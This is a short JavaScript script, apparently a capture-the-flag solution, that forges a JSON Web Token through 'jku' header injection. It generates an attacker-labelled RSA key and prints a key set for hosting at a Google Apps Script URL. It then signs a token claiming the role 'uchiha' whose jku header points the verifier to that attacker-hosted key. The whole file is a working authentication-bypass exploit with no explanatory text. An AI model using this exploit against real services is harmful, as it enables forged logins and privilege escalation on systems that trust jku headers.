import { generateKeyPair, exportJWK, SignJWT } from "jose";

async function run() {
  const { publicKey, privateKey } = await generateKeyPair("RS256");
  const publicJwk = await exportJWK(publicKey);
  publicJwk.use = "sig";
  publicJwk.alg = "RS256";
  publicJwk.kid = "attacker-key";

  const jkuUrl = "https://script.google.com/macros/library/d/11qE44J8MC6Oz0d-FN2Pi0AKr1qoc-yAzhThdr3uEwFvJavv9p2PoIUFZ/2";

  const token = await new SignJWT({ sub: "attacker", role: "uchiha" })
    .setProtectedHeader({ alg: "RS256", kid: "attacker-key", jku: jkuUrl })
    .setIssuedAt()
    .setExpirationTime("2h")
    .sign(privateKey);

  console.log("=== GOOGLE SCRIPT JSON ===");
  console.log(JSON.stringify({ keys: [publicJwk] }, null, 2));
  console.log("=== JWT TOKEN ===");
  console.log(token);
}

run();